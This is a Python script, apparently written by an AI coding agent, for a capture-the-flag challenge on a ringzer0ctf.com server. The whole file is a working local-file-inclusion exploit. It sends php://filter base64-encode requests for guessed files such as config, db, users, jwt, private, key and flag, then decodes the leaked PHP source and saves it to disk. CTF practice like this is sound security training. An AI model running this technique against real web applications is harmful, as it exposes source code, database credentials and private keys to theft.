#!/usr/bin/env python3
import base64
import re
from pathlib import Path
from urllib.parse import quote

import requests


BASE = "http://challenges.ringzer0ctf.com:10351/"
OUT = Path("solve/attempt-codex-01/source_dump")
FILES = [
    "index",
    "login",
    "home",
    "config",
    "db",
    "database",
    "users",
    "user",
    "flag",
    "jwt",
    "private",
    "public",
    "key",
    "vendor/autoload",
]


def extract_container(text):
    match = re.search(r'<div class="container">(.*?)</div>', text, flags=re.S)
    if not match:
        return ""
    return re.sub(r"<[^>]+>", "", match.group(1)).strip()


def main():
    OUT.mkdir(parents=True, exist_ok=True)
    session = requests.Session()
    session.headers.update({"User-Agent": "codex-source-dump/2.0"})
    for name in FILES:
        url = BASE.rstrip("/") + "/" + quote(f"php://filter/convert.base64-encode/resource={name}", safe="/:=.-")
        response = session.get(url, timeout=15)
        blob = extract_container(response.text)
        print(f"=== {name} status={response.status_code} blob_len={len(blob)} ===")
        if not blob or "Warning" in blob or "failed to open" in blob:
            print(blob[:500])
            continue
        try:
            raw = base64.b64decode(blob, validate=False)
        except Exception as exc:
            print(f"decode_error={exc!r} sample={blob[:120]}")
            continue
        path = OUT / f"{name.replace('/', '__')}.php"
        path.write_bytes(raw)
        print(raw.decode("utf-8", errors="replace")[:3000])


if __name__ == "__main__":
    main()
